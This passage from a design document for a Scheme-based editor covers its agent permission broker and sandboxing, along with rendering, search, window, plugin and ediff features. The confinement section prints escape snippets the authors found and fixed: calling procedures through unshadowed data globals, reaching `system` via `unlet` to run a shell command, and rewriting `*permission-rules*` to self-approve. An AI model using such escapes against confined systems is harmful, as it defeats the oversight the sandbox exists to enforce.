socket is — the same client, the same authority, a different actor. The flag is
a *depth* rather than a boolean, because a macro replaying keys calls
`handle-key` from inside `handle-key` and a flag cleared on the inner return
would report the outer one as no longer a keystroke.

An agent that also holds `handle-key` can of course synthesize the keystroke.
So this is a control on **programmatic** use and not a sandbox: a profile that
must not reach the shell at all should not be granted `handle-key` either.
Saying that plainly is better than implying a guarantee it cannot make.

**A program cannot approve itself.** The supervisor is the oldest connected
client that is not the requester — the human who started the session. If there
is no such client, the answer is **no**: nobody to ask is not the same as
nobody objecting, and a lone agent must not be able to approve its own request
by being alone.

**Rules come in two grains, because the request does.** An exact rule answers
one request; a **kind** rule answers a whole class of them. That second grain
is not a convenience — keying "always" on a free-text detail alone makes it
nearly useless against an agent, where every call differs: "always allow `git
status --short`" will not cover `git status`. The picker therefore offers *allow
every read* beside *allow always*, and an exact rule outranks a kind rule, so
"never this one" survives "allow everything of this sort".

Where the kind comes from is the interesting part — see below.

**Answering is granted to nobody.** `permission-answer` and
`permission-requests` are in no profile's grant list. The supervisor reaches
them through the picker and the keymap, both of which run the stored rootlet
closure; a client that could *name* them could approve another agent's request,
or read the command strings another agent is waiting on.

`permission-test.sh` drives it with two real clients on one session, because
the whole point is that the asker and the answerer are different actors — a
batch run is trusted and never brokered, and a single client has nobody to
approve it. It covers the pending/retry cycle, one-shot consumption, always and
never, both modes, the keyboard exemption, the ungranted answer path, and the
lone-client denial. The pure decision table is in `test.sh`, where a batch
caller is trusted however it is wrapped — `core-current-profile` reports the
process's authority, not the injected environment's, which is precisely why the
live test has to exist.

### One permission system, and the agent's own classifier

ACP's `session/request_permission` **is** the integration point: under that
protocol the agent does not own the decision, it hands it to the client. So
there is one permission system here and not two. The first version of the ACP
plugin got this wrong — it had its own `acp-permission` option, its own
ask/allow/deny, and its own picker, none of which knew about the broker. Two
things to configure, two prompts, and only one of them could remember anything.
That option is gone; `acp--serve-permission` calls `request-permission` like
everything else.

**ACP is the case the broker is best at.** The awkward part of the broker is
that a socket `EVAL` cannot wait for an answer — its reply is owed on the one
event loop the human needs *in order to* answer — so that path returns
`pending` and retries. ACP is asynchronous, so there is nothing to work around:
the JSON-RPC request simply goes unanswered until a human decides. The
continuation argument to `request-permission` is that deferral, and the retry
dance disappears.

**The kind comes from the agent.** `toolCall.kind` — read, edit, execute,
fetch, delete, move, search — is the agent's own classification of what it is
about to do, and it is exactly the grain "always" wants:

```
allow once: batch: agent edit write /tmp/notes.txt
allow always
allow every agent edit
deny
deny always
deny every agent edit
```

Rebuilding that classification by pattern-matching the title would be inventing
a worse copy of something the asker already told us. Answering is expressed
back in the agent's own vocabulary too, by choosing from the option list it
sent — replying with an `optionId` it never offered would be a protocol error
dressed up as an answer.

One caveat that stays true: an agent may apply its own configuration *before*
asking. If a tool is pre-approved in the agent's own settings it never reaches
us. We cannot see that and arguably should not — so "one approval point" holds
for everything the agent chooses to ask about, which is not a guarantee that it
asks about everything.

### Knowing without looking

Three surfaces, in increasing order of how far away you are.

The **prompt** is already a global overlay: `screen_rows` paints the picker
below whatever buffer you are in, so an approval never requires navigating to
the agent's transcript.

The **status line** carries a standing count — `⧗ 2 waiting` — beside the
diagnostics mark. That exists because a message scrolls away and a dismissed
picker leaves nothing behind; an approval waiting in the queue is precisely the
thing an editor must not lose track of. `space P` answers whatever is in it.

Anything **outside the editor** is a hook, not a feature. The ACP plugin
declares `agent-needs-input`, `agent-turn-ended`, and `agent-message`, and the
broker declares `permission-requested` and `permission-answered`.
`agent-needs-input` is the one worth having by name: it fires the moment a
human becomes the bottleneck. `95-agent-notify.scm` is the shipped example —
it probes for `notify-send`, `terminal-notifier` or `osascript`, and fires one
as a **background job** rather than a capture, because a wedged notifier must
not hold the event loop the agent and the human are both waiting on. The editor
does not grow a notification subsystem when three of them are already installed.

### Colouring what a grammar has no word for

Until this, the only thing that could tint a byte was tree-sitter: the render
model's `highlights` came from `ts-current-highlight-spans` and from nowhere
else. That one restriction blocked four unrelated things at once — search
matches, TODO keywords, spelling, matching-bracket emphasis — none of them
syntax, all of them the same *shape* as syntax.

A decoration is a **provider**, not a stored span list: a procedure called with
the render window's byte bounds, returning `(start end face capture)` spans
inside them. Storing spans instead would need invalidating on every edit, which
is the trap `folds.scm` had to make the owner solve by re-asserting. Computing
on demand has no such problem — and it is affordable for exactly one reason:
the window is small and bounded, so a provider scans a few kilobytes rather
than a buffer.

That reason is also the contract, and it is worth stating as a rule: **a
provider runs on every frame**, so it must be window-bounded. One that reads
`core-buffer-text` has reintroduced the cost the movement rewrite and the
highlight window cache were built to remove, and it will be felt as latency on
every keystroke. A test asserts a provider is handed the window bounds and not
the buffer.

Measured on a 468 KB C buffer at the radius a normal terminal asks for: 4 ms a
frame with the decoration active and 4 ms without — indistinguishable. At the
32 KiB maximum radius, with a pathological pattern matching on every line (769
spans in one window), it costs 7 ms on top of 29.

Two things are contained rather than trusted: a provider that raises loses its
own spans and not the frame's syntax colouring, and a span of the wrong shape
is dropped rather than reaching the viewer. A render that throws is a black
screen, which is the worst possible way to find out a plugin is wrong.

The viewer needed one change beyond the faces: where several spans cover a
byte, the **narrowest** wins. Sorted order gave the widest, which is exactly
backwards — a TODO inside a comment, or a search match inside a string, is the
more specific thing to say and is the whole reason the decoration was asked
for.

**Search matches are the first consumer**, and the reason it was built.
Searching without seeing where the other matches are is the most missed thing
about a search: `n` walks a list you cannot see. `escape` in normal mode clears
the pattern, because leaving the buffer stippled long after you stopped caring
is its own annoyance. `hl-todo`, spell-check squiggles and `rainbow-delimiters`
are now ordinary plugins rather than blocked work.

### Themes, and the last hardcoded thing in the render path

Everything about *what* is drawn had already moved into Scheme — which bytes
are a keyword, which lines carry a git mark, which spans are a search match —
and then the viewer turned each of those into a colour from a dictionary
compiled into it. Eleven ANSI escapes in a Python file, unreachable from an
init file. That was the last piece of editor policy still living in a client,
and it is the piece a user changes most.

A face is now a **name and a set of attributes**, and the attributes are
written in a vocabulary about appearance rather than about terminals:

```scheme
(set-face "keyword" '((fg . "magenta")))
(set-face "comment" '((fg . 245) (italic . #t)))
(set-face "error"   '((fg . "#c74b4b") (bold . #t)))
```

`fg` and `bg` take a named colour, a 0–255 palette index, or `#rrggbb`; the
flags are `bold`, `dim`, `italic`, `underline`, `reverse`. Not `"\x1b[35m"`.
The difference matters for the same reason the render model carries byte
offsets and not screen rows: a viewer that is not a terminal — a GUI, a web
client, a screenshot renderer — can map `magenta` and `#7a3fbe` to whatever it
draws with, and can do nothing sensible with an SGR sequence but replay it.
The terminal viewer's whole remaining job is one function, `sgr`, turning an
attribute set into escape parameters.

**A theme is stored as its overrides**, and laid over the built-in defaults
rather than replacing them:

```scheme
(define-theme "dim-comments" '(("comment" . ((fg . 240)))))
(set-option "theme" "dim-comments")
```

Two things follow, both wanted. A theme can be three lines instead of
thirty-five. And a face added by a later version of the editor gets its default
appearance under a theme written before it existed, rather than rendering as
nothing at all. The image ships exactly one theme, `default`, and it is
**empty** — an empty theme means the built-in faces, which is what makes adding
theming change nothing about how the editor looks until a theme is asked for.
`config/plugins/05-themes.scm` ships `mono` (structure by weight alone, no
colour), `night` and `day`, plus `space T` for a picker; they are a choice, not
a mechanism, so they live in a plugin the way dired and magit do.

The face set is every distinguishable thing the viewer paints, not only syntax.
The status line, the gutter bars, the fold marker, the line numbers, the window
headers, the completion menu, the diagnostics, the picker and the which-key
column were as hardcoded as the keywords were, and all thirty-five are now
named faces.

**The table does not travel on the frame.** A frame is sent on every keystroke
and the faces change once a session, so `render-view-window` carries a
`faceSerial` and the viewer re-fetches `(render-faces)` only when that moves —
the same arrangement as `recenterSerial` and the window list. A test asserts
the frame carries the serial and not the colours, and that a viewer asked to
refresh three times at one serial makes one round trip.

Three failures are contained rather than trusted. A face nobody has an opinion
about paints plainly instead of raising, because a plugin may emit a face this
viewer never heard of and unstyled text is the readable failure. An attribute
is validated at `set-face`, so a typo reports at the line of the init file that
wrote it rather than as a stray escape on screen. And the viewer keeps the
default table compiled in, so an image too old to answer `render-faces` — or a
face a theme forgot — still renders.

### Compile, and walking the errors

Almost none of this is new machinery. `spawn-line-job` already streams a
command's output a line at a time, `append-job-buffer-line` already writes those
lines into a buffer through an ordinary transaction, the picker already presents
a list, and decorations can now mark a byte the compiler complained about. What
was missing is the small thing that joins them: turning
`src/main.c:12:5: error: …` back into a place.

`space x` is the build leader — `x` compile, `r` recompile, `n`/`p` walk the
locations, `l` pick one, `b` show the output, `k` stop it. It registers itself
as a hint mode, so which-key lists it.

**Parsers are a registry, not one regular expression.** Compiler output is not
one format, and the differences are not the kind a single pattern absorbs
gracefully: Rust puts the location on a continuation line beginning with `-->`,
Python writes `File "x", line 7`, and everything gcc-shaped writes
`path:line:col:`. Each of those is five lines of string work and a predicate;
one regular expression covering all three would be unreadable and would still
not cover the fourth. `register-error-parser` takes the fourth.

The gcc-shaped parser **splits on colons and validates** rather than matching a
pattern, and that is what makes it reject

```
make: *** [Makefile:5: all] Error 1
```

with no special case at all — the field where a line number belongs is not a
number, so it is not a location. A regex loose enough to accept every real
location tends to accept that line too, and then `next-error` walks you into
the middle of a Makefile.

Order is precedence, and the specific parsers are registered first. That was
not the original order, and the test that caught it is the one worth keeping: a
rust `  --> src/lib.rs:7:9` was being swallowed by the gcc parser, which
happily produced a path of `"  --> src/lib.rs"` — a location that opens
nothing. The gcc parser now also refuses a path with **leading whitespace**,
because that is what a continuation line looks like.

The locations **decorate the source buffer**, which is the first use of
`decorations.scm` that is not a search: an error you can see in the file beats
one you have to walk a list to find. The provider is window-bounded like every
other, converting only the locations whose line falls inside the slice.

`config-test.sh` runs a real build script through a live session, because
nothing about the async half is visible to a batch run: the job streaming into
the buffer as it goes, the locations accumulating as lines arrive, and the
summary when it exits. Writing it caught a good one — the probe hung, because
the client name was not in that test's capability map, the session refused the
connection, and `recv` on a closed socket returns empty forever. It now fails
loudly instead of spinning.

### The gutter

`decorations.scm` gained a second channel, because there are two ways something
that is not the text gets drawn: a colour on a **byte** and a mark beside a
**line**. Git's changed-line bars are why it exists; breakpoints or coverage
would use the same channel.

A gutter provider takes no arguments and returns `(line kind)` pairs for the
whole buffer, absolute and 0-based — deliberately unlike a decoration provider,
which is handed the window. Marks are a handful of lines rather than a span per
token, so returning them all and letting the window filter is cheaper than
making every provider redo line arithmetic per frame.

The viewer's gutter is now a mark column plus the optional number column, and
**each is paid for only when something asked for it**: a buffer with no marks
and no line numbers keeps every column it had. A bar rather than `+`/`-`/`~`,
because the colour already says which and a bar reads as a margin instead of as
content someone typed.

`45-git-gutter.scm` fills it, and the whole classification is one observation:
`git diff -U0` prints hunk headers and nothing else, and a hunk header already
*is* the answer.

```
@@ -2 +2 @@       line 2 replaced         modified
@@ -3,0 +4 @@     nothing became a line   added
@@ -5 +5,0 @@     a line became nothing   deleted
```

The old side's count says whether anything was there, the new side's says
whether anything is there now. No diff library, no line-by-line comparison, no
state — `git diff` was going to be right about this before we were.

**When it recomputes is the only real design question**, and the answer is a
constraint rather than a preference. Running git on every keystroke is out: a
subprocess costs milliseconds and the render budget is four of them, and there
is no idle timer in the event loop to debounce against. So it recomputes on
open, on save, and on `space g g`. That makes the marks describe the file on
**disk** — which is less a compromise than a definition, since `git diff`
compares HEAD to the working tree and at exactly those two moments the buffer
*is* the working tree. Unsaved edits are already marked, by the `[+]` in the
status line.

### which-key

A prefix you have to remember is a prefix you do not use. This costs almost
nothing here, because the keymaps are ordinary data and `key-bindings` already
reads them — the hint is a query answered on the frame the mode changes, and
the viewer paints as many `key command` columns as fit, dimmed, below the
buffer.

Keys and command names only, no documentation: a leader has twenty bindings and
the screen has room for the keys. `space ?` is still there for the prose.

There is **no delay**, which is a deliberate difference from Emacs. Emacs waits
half a second because its popup also fires for prefixes you know by heart and
would flicker; here it appears only for modes declared as *hint modes*, which
are exactly the ones you are stuck in and want the list for. A delay would also
want a timer in an event loop that has none, and adding one in order to make an
answer arrive more slowly is a poor trade.

Hint modes are declared rather than guessed, because "a mode with a keymap and
no default" would also match `dired` and `git-status`, which are places you
live rather than prefixes you are passing through. The stock prefixes register
themselves and a plugin's leader adds one line:

```scheme
(add-hint-mode "git-leader")
```

### Discoverability

With two hundred commands and thirty-odd modes, "what does this key do" needed
an answer. Everything in `help.scm` is *derived from the live registries*
rather than written down, so an extension's or a user init file's bindings
appear without registering anything and the documentation cannot drift from
behaviour — a test binds a key at runtime and finds it in the listing.

`space ?` opens a picker over the current mode's bindings, showing key, command
and documentation, and choosing one runs it. `space h` prompts for a key and
reports what it does. Both leave the leader mode before reading `(mode)`: they
are *reached through* the extension leader, so without that they would describe
the leader's own bindings rather than the ones the user was just using. Control
characters get readable labels (`<space>`, `<ret>`, `<ctrl-n>`) since a raw
byte is not something a listing can show.

The introspection is signed read authority, so an agent can query the key
dispatch the same way it queries the callable surface — the API projection
already describes the procedures, and this describes what the keyboard does.

### Fuzzy finding, and external finders

External finders are interactive terminal programs, but this editor is a
headless server whose viewers are separate client processes: there is no
terminal for `fzf` to take over, and a session may have several viewers at
once. Every such tool also has a **non-interactive filter mode** (`fzf
--filter`, `sk --filter`, `fzy -e`) that reads candidates on stdin and writes
ranked matches to stdout. That is the integration point — the external tool
*ranks*, and the editor's own picker renders and selects. One mechanism then
serves every picker in the editor rather than a single bespoke file widget.

`register-fuzzy-provider` names the filter command; `fuzzy-filter` is the one
entry point every picker uses. Neither the finder nor the candidate source is
required. A built-in matcher (subsequence, scoring consecutive runs and
word-start matches so `fb` ranks `foo/bar.c` above `fooberry.c`) is the
default, and if a registered tool turns out not to be installed the filter
silently falls back rather than failing the picker. The provider's *ordering*
is taken as the ranking and never re-sorted — the test fixture deliberately
reverses to pin that. An exit status of 1 with no output means "no matches",
which is a real answer, while 127 means the command does not exist, which is
the fallback case.

Filtering lives in the **picker itself**, which is what makes it available
throughout: commands, references, symbols, marks, buffers and help all narrow
through the same path. `/` starts filtering in any picker, and
`open-fuzzy-picker-for` opens filter-first so typing narrows immediately with
ctrl-n/ctrl-p to move, as an external finder behaves. The two live in separate
modes because key bindings are consulted before a mode's default, so typing `j`
had to mean "narrow" in one and "move" in the other.

`space f` finds workspace files and `space ,` finds open buffers. The candidate
source is external too and falls back through `git ls-files`, `rg --files`,
`fd`, then `find`, so listing respects `.gitignore` in a repository and still
works in a bare directory with none of those installed.

Registering a finder names a program to run, so it is trusted; *using* the
configured one is not, because the command is fixed by that registration and
the query and candidates are shell-quoted — the same reasoning that lets the
git surface be edit authority while `pipe-selections` is trusted-only.

### Window splits

The core gives each connection **one** current-buffer pointer. Rather than
widening that, windows are Scheme policy: a client holds a layout and an active
window, and the native pointer simply follows whichever window is active.
Nothing in the core learns that splits exist — which is the boundary rule
working as intended, since nothing about splitting needs native correctness,
latency, or resource authority. Splits in both directions cost **zero** native
lines.

The layout is a **tree**, not a list, because that is what mixing the two split
directions requires: splitting a window that already sits beside another has to
subdivide *that window's* space, not the whole screen. A node is either

```
(leaf buffer selections)
(split axis child child)      axis is 'rows (stacked) or 'columns (beside)
```

Leaves in left-to-right, top-to-bottom order are the windows, and the active
window is an index into that order — so navigation stays a flat sequence even
though the layout nests. Closing a window collapses the split that held it,
since a split with one child is just that child.

A window carries **its own selections** rather than deferring to the per-buffer
selection store, so two windows on the same buffer have independent cursors —
the whole point of splitting one file to compare two places in it. State is
created lazily, so a client that never splits has no layout at all and behaves
exactly as before.

`ctrl-w` is the window leader: `s` splits **stacked** and `v` splits **side by
side** (as `:split` and `:vsplit` do), `c` closes, `o` keeps only the active
window, and `w`/`p` move between them. Closing the last window is refused,
since a client with nothing to look at is not a representable state. `ctrl-l`
recentres the active window; see [The viewport](#the-viewport) for why that
command does not itself scroll anything.

Geometry is emitted as **fractions** of the client area rather than rows and
columns, because the render model is viewer-neutral: the editor does not know
how large a terminal is, and a viewer that does maps fractions onto whatever it
has. A split divides its own space evenly, so nesting subdivides correctly — a
window split beside another and then split again gets a quarter of the width,
not half the screen. s7 keeps exact rationals and `1/2` is not JSON, so the
fractions are emitted as decimals.

Rendering is the interesting part. The core can only present one buffer at a
time, so `render-windows` makes each window active in turn, captures its slice,
and puts the client back exactly where it was — a test asserts the buffer,
selections and active index are unchanged afterwards. `render-view-window`
carries a `windowCount`, so only a split client pays for the second round trip.
The viewer composites the windows onto a 2D cell grid under their own headers,
dimming the inactive ones, and each window paints through the same styling path
as a single view so selections and syntax colour behave identically inside a
split. Clipping a window to its column is ANSI-aware: escapes are copied
without being counted toward the width and a reset is appended, so truncation
never cuts through a sequence or leaves a colour switched on.

Two ordering hazards are worth naming. Selecting a window must *not* fold live
state back first when the caller has just rearranged the tree, or closing a
window writes the departing buffer into the slot that index now refers to. And
`window-buffers` folds live state in before reading, because switching buffers
does not go through the window layer and the stored record for the active
window is stale until something syncs it.

Splitting is covered at both layers deliberately. `test.sh` checks the layout
tree and the fractional geometry for stacked, beside and nested cases;
`viewer-test.sh` drives `ctrl-w v` then `ctrl-w s` through a **real profiled
client** and checks the composited screen, because batch code runs trusted and
therefore cannot catch a missing capability grant.

### Keyboard macros

`q` starts recording into a register and `q` again stops it; `@` replays. What
is recorded is the **key stream**, not a list of commands. That sounds like the
less structured choice for a Scheme editor, but it is the more faithful one:
keys are what `handle-key` dispatches, so a recording captures mode changes,
text typed in insert mode, and characters entered into a prompt or picker
filter — none of which are commands. A test pins that `i H i escape` replays as
literal typing. Replaying feeds the keys back through the same dispatcher, so a
macro can do exactly what a person could and nothing more.

A macro lives in an ordinary **register**, because a register already holds a
list of strings and a key sequence is exactly that; macros therefore inherit
the register picker and the typed register lanes with nothing macro-specific.

Two details keep it honest. The key that *stops* recording is dispatched before
the stop runs, so it is dropped — otherwise every macro would end by stopping
itself. And replaying inside a recording stores the invocation rather than the
expansion, so a macro that calls another stays compact instead of inlining it.

Key dispatch is the hot path, so recording hangs off a single `*key-observer*`
variable that is installed only while some client is recording; when nobody is,
the cost is one test per keystroke.

### Small text operators

`~` swaps case, `space u` / `space l` change it, `space s` wraps the selections
in a delimiter and `space S` unwraps them, and `space w` strips trailing
whitespace. Each has the same shape — read the selections, compute one
replacement each, commit once — so multicursor support and single-transaction
undo come for free rather than being implemented per operator.

Case conversion is ASCII-only, deliberately: s7 strings are byte strings, and a
byte-wise upcase of UTF-8 would corrupt multibyte characters, so bytes above
ASCII are left alone (`café` becomes `CAFé`). Unwrapping removes a delimiter
only when both ends actually match, and trimming a clean buffer commits nothing
rather than manufacturing a version.

### The jump list

Three things now move you a long way — a grep result, a definition, a
fuzzy-found file — and none of them left a way home. `ctrl-o` goes back and
`ctrl-i` forward, with browser semantics: going back from a position records it
so forward returns there, and jumping somewhere *new* discards the forward
history. `space o` lists the recorded places in a picker.

The design decision worth stating is **what counts as a jump**. If ordinary
motion filled the list, going back would mean going back one character, so
nothing here hooks the movement layer; the handful of long-distance entry
points call `record-jump` themselves. That makes "these are the moves you can
undo" an explicit, readable list rather than an emergent property, and a test
pins that `j`, `l` and `w` record nothing.

Recording happens when a jump is **requested**, not when the cursor finally
moves. Some jumps resolve asynchronously — a definition arrives from a language
server with no current client — and the position being left is only unambiguous
in the requesting client's own turn. A recorded position can also outlive what
it pointed at, so a vanished buffer is reported rather than jumped into and an
offset past a shrunken buffer is clamped.

### Project-wide search

`space /` prompts for a pattern and `space *` searches for the current
selection. The searcher is external and interchangeable, exactly like the fuzzy
ranker and the file lister: ripgrep when installed, plain `grep` otherwise, and
the parser accepts either output shape rather than assuming a tool. Results
land in the **ordinary picker**, so they narrow fuzzily for free and choosing
one jumps through the same machinery a definition jump uses — the cursor lands
on the match, not merely in the file.

Two parsing details earn their keep. A path may contain a colon, so the
path/line boundary is the first field that is a *line number* rather than
simply the first colon: `od:d/x.c:3:9:hit` is the path `od:d/x.c`. And a
searcher invoked with an explicit path reports `./src/a.c`, so the prefix is
stripped to the path a user would recognise.

`visit-location` is deliberately generic — not LSP-specific — so any producer
of file positions can reuse it. It skips steering when a client visits a
location itself, since opening the file already moved that connection; that
also makes it work in the batch host, where there is no session event loop for
`core-steer-client` to reach.

### The command prompt

`:` prompts for a command name and arguments, split on spaces, so `:edit
/tmp/x` and `:search cat` work like any other call. This matters because the
command registry is *open*: an extension or a user's init file adds commands
that no keymap knows about, and without a way to name one they would be
unreachable. A mistyped name reports through the message surface rather than
raising into the key dispatcher. `space :` opens a picker over every registered
command with its documentation, so what an extension added is discoverable
without reading its source.

`edit`, `write`, and `buffer` expose the existing file and buffer procedures as
commands. With these plus the prompt and search, the editor is drivable from
the keyboard alone, and `viewer-test.sh` proves it end to end rather than
feature by feature: through the real terminal viewer it runs `:edit FILE`, `j`,
`/beta` ⏎, `c ZETA` escape, `:write`, and checks the bytes on disk. Because the
cursor is on the second line when the search runs, the edit must land on the
*second* `beta` — so the assertion also pins search starting from the cursor
rather than the buffer start.

### Search as a selection producer

Search is not a cursor motion here. Following the Kakoune model, every search
entry point *produces selections*, so the ordinary operators compose with it
without knowing search exists: `select-all-matches` turns a pattern into one
selection per hit, and `delete-selections` then edits all of them — multicursor
editing falls out of the two features meeting, with no search-aware operator.
`select-matches-within` keeps only the hits inside the current selections, so a
search can be scoped by whatever selected it. `search-next`/`search-previous`
step through matches from the primary range and wrap at both ends, and the
pattern is remembered *per identity*, so `n`/`N` repeat a client's own search
and two clients never clobber each other's.

Matching is over byte offsets like every other coordinate in the image, so a
multibyte pattern matches its exact bytes, and matches never overlap (each scan
resumes at the previous hit's end). Match producers set selections through the
*raw* setter: `set-selections` merges touching ranges, which is right for
user-supplied selections but would silently collapse adjacent matches — every
character of `aaaa` matching `a` is four cursors, not one. This first form matches literal text; a
regular-expression engine is a subsystem of its own, and the entry points would
keep their shapes if it replaced the matcher underneath. The projected agent
Replacement follows from the same composition: `replace-all` selects every
match and then runs the ordinary multicursor replace, so a rewrite is **one
transaction** undone by a single `u`, inheriting authorship and the change
stream with no replace-specific edit path. `replace-within` bounds the rewrite
to the current selections exactly as scoped search bounds a search, and
`:replace old new` drives both from the keyboard. The projected agent
surface is two fixed-arity procedures, since the exact-arity contract system
cannot describe the variadic interactive forms: `search-buffer` reports where
matches are (read authority, so a readonly agent may locate text) and
`select-matches` turns them into selections (edit authority). The test suite
asserts the composition with `delete`, both wraparound directions, selection
scoping, multibyte bytes, the `n`/`N` recall, and that confinement split.

### What a confined profile can actually reach

Three things were wrong with the confinement, and they were found by attacking
it rather than by reading it. All three are the same mistake: treating the
injected environment as a **blacklist of dangerous procedures** rather than as
a whitelist of everything.

**Data globals were not shadowed at all.** The sweep skipped any binding that
was not a procedure or a macro, on the reasoning that authority is something
you call. A free variable that is not injected resolves in the rootlet, and
this editor's data globals are registries *full* of procedures — so

```scheme
(apply (car (cdr (assoc "delete" *commands*))) (list))
```

edited the buffer from a `readonly` profile. `*commands*` alone is a hundred and
fifty procedures; `*hooks*`, `*keymaps*`, `*decorations*`, `*pickers*` and every
`*…-provider*` were the same door. Every grant list in `capabilities.scm` was
decoration. `set!` on one of those names wrote *through* to the rootlet, so a
confined client could also rewrite `*permission-rules*` to approve itself, and
`*stdout*` plus the granted `format` reached the session's own output. The
sweep now shadows every binding whatever its type, and `set!` lands on the
shadow.

**Shadowing has a ceiling, and the failures were being swallowed.** s7 marks
twelve rootlet symbols constant, and `varlet` refuses them in *any* environment
— the deny loop caught that failure and moved on. One of the twelve is `unlet`,
whose entire purpose is to hand back the original value of every built-in that
has been shadowed. That is the sandbox undone, in one expression:

```scheme
((let-ref (unlet) (string->symbol "system")) "echo pwned")
```

— a shell command from a `readonly` profile. Since no arrangement of injected
bindings can hide a constant symbol, these are refused at the **source**: the
request's text is read and rejected whole if any form mentions one. That is
sound rather than a patch over a symptom, because naming a binding is the only
way to reach one once the data globals are shadowed — every primitive that
turns a symbol back into a value is either shadowed or on that list. A quoted
occurrence is refused too; rejecting `(assoc 'let-ref table)` is a false
positive, and the alternative is a scanner that has to know which positions
evaluate, which is how this kind of check usually ends up wrong.

The swallowing is the part worth keeping in mind. The sweep now **raises** when
it meets an unshadowable symbol it does not know about, so an s7 that adds a
constant binding breaks the image loudly instead of quietly opening a door, and
a test asserts that the set of symbols `varlet` refuses is exactly the two inert
constants (`else`, `pi`) plus the refusal list.

`else` is on that inert list for a reason worth naming: it is not a value a
caller uses, it is the symbol `cond` looks for, and shadowing it turned every
`cond` fallthrough in confined code into a call to the deny stub.

### Extensions are trusted, deliberately

An extension runs with the full authority of the image: it can redefine any
command, wrap any procedure, and call anything the editor can call. That is a
**decision, not an omission** — the Emacs position, and the reason `.emacs` is
worth having.

It sits beside a capability system that confines clients to the byte, which
looks like an inconsistency and is not. They guard different boundaries. An
agent arriving over a socket is *not you*: it gets `readonly` or `editor`, an
allowlist-complement sweep denies everything ungranted, and arbitrary shell
stays out of reach. A file in your own configuration directory *is* you, and
asking you to grant yourself permission to edit your own editor would be
security theatre. Confining extensions would also be self-defeating: the
sandbox would have to grant essentially everything for a plugin to be useful,
at which point it protects nobody and only makes plugins harder to write.

The practical consequence is worth stating plainly: **installing a Kmacs plugin
is running arbitrary code**, exactly as installing an Emacs or Vim plugin is.
Read what you install.

### Plugins are a directory

`plugins/` beside the init file; every `.scm` in it is loaded in **name order**
after the init file itself. That ordering is the entire mechanism — a plugin
can rely on the init file's options being set, and numeric prefixes
(`10-foo.scm`, `20-bar.scm`) order plugins against each other without inventing
a dependency system for a problem nobody has yet. Non-`.scm` files are ignored,
so a README beside them is fine.

One plugin's failure stops neither the others nor the editor: each load is
contained and reported through the ordinary message surface.

`reload-config` re-reads the init file and every plugin without restarting,
which matters more here than in a single-process editor — this is a persistent
server with clients attached to it.

Reload has one hazard worth naming. `add-hook` **appends**, so re-running a
config that adds hooks would double them every time, and a handler that fires
twice per save is a worse bug than needing a restart. The hook table as it
stood when the stock image finished loading is therefore snapshotted, and a
reload restores that snapshot before re-reading anything; a test reloads three
times and asserts the handler count is still one.

What reload does *not* do is undo a definition. A command or binding you have
since deleted from your file stays until the session restarts, because nothing
records that the config was what created it. Emacs behaves the same way, and
pretending otherwise would be worse than saying so.

### The shipped configuration

`config/` is a working configuration, loaded the way a user's would be:
`config/init.scm` plus `config/plugins/*.scm`. Point `KMACS_INIT` at it, or
copy it to `~/.config/kmacs/`.

| plugin | what it adds |
|---|---|
| `05-themes.scm` | `mono`, `night` and `day`, and a theme picker — `space T` |
| `10-lines.scm` | `duplicate-line`, `join-lines`, `move-line-up`/`down` |
| `20-case.scm` | `snake_case` / `kebab-case` / `camelCase` / `PascalCase` conversion |
| `30-on-save.scm` | trim trailing whitespace on save; optional LSP format |
| `35-compile.scm` | run a build, walk its errors, mark them in the source — `space x` |
| `40-lines-bulk.scm` | `sort-lines`, `reverse-lines`, `deduplicate-lines` |
| `45-git-gutter.scm` | changed lines marked in the margin |
| `50-dired.scm` | a directory editor: navigate, descend, open — `space e` |
| `55-ediff.scm` | two buffers side by side, copying hunks either way — `space =` |
| `60-magit.scm` | diff viewing, **hunk-level** staging, commit, log — `space g` |
| `70-acp.scm` | an Agent Client Protocol client; agent writes arrive as proposals — `space a` |
| `75-tmux.scm` | a terminal, by viewing a tmux pane rather than emulating one — `space t` |
| `80-org.scm` | org mode: outline folding, TODO keywords, an agenda — `space m` |
| `90-org-roam.scm` | a Zettelkasten over those files: nodes, links, backlinks — `space r` |
| `91-org-roam-dailies.scm` | one note per day, as a capture template — `space r d` |
| `95-agent-notify.scm` | desktop notification when an agent is waiting on you |

They are all compositions over existing pieces rather than new operations, so
they inherit multicursor behaviour and undo grouping without asking for it, and
they are covered by the suite — if plugin loading, ordering, or anything they
build on regresses, the tests fail rather than the config silently going quiet.

Three things they taught, which is the point of shipping real ones:

**A save hook that fires after the save is useless.** `buffer-saved` runs once
the file is on disk, so format-on-save — the reason anyone wants a save hook —
could not use it. `buffer-saving` was added alongside it, firing *before* the
write, so what a handler changes is what lands.

**Case conversion has to compare source characters.** Splitting on capitals by
looking at the word accumulated so far sees only downcased text, so every
capital appears to follow a lowercase and `HTTPServer` shatters into
`h_t_t_p_server`. The rule is: a capital starts a word when the character
before it is not a capital, *or* when it is but the character after is
lowercase — which is what keeps `parseJSONReply` together as
`parse_json_reply`.

**Exemptions keyed on filetype silently never fire.** Filetypes exist only
where a tree-sitter grammar is registered, so a `.md` file reports `""`. The
first version of the trim-on-save exemption was keyed on filetype and therefore
ate Markdown hard breaks — two trailing spaces, which are significant — while
appearing to have an exemption for exactly that. It matches on the file
extension instead.

### ediff

Emacs's ediff is a control frame driving two or three windows. The control
frame exists because Emacs needs somewhere to put a keymap belonging to neither
buffer — and here a client's **mode** is already that place, so the apparatus
reduces to a per-client session record, the split the editor already has, and
single keys acting on the current hunk. As in ediff the cursor *follows* the
hunk rather than choosing it, which is what makes `n a n a` a sensible way to
work through a file.

`space =` picks another open buffer to compare the current one against. Then
`n`/`p` move, `a` puts the left pane's version in the right, `b` the reverse,
`g` re-diffs, `q` ends it. `a` and `b` name the **panes**, not directions, which
is how ediff reads them.

**The diff comes from `diff`**, for the same reason the clipboard is `! wl-copy`
rather than a module: it is a program that reads text and writes text, so it is
a pipe and not a feature. Writing a Myers implementation here would have been implementing
a dependency that is already installed.

Its **default** output format is the reason this fits so well:

```
2c2
5c5,6
1a2,3
2,3d1
```

That is already a two-sided hunk list — both sides' line ranges, no context
padding — which is exactly what a side-by-side comparison needs and what
unified output would make us reconstruct. It is also the most portable thing
diff has: POSIX specifies that format and every diff prints it with no flags.
Converting it is arithmetic on two ranges, since `a` carries the line *after*
which to insert, which as a 0-based insertion point is already the right
number, and `d` says the same about the other side.

The tool is **registered by name and selected by name**: `set-option` is
granted to the editor profile, so an option holding a command string would let
a confined agent name any program and have the editor run it. Registering is
trusted; choosing among what is registered is not.

The buffers are written to a `mktemp -d` directory from Scheme rather than
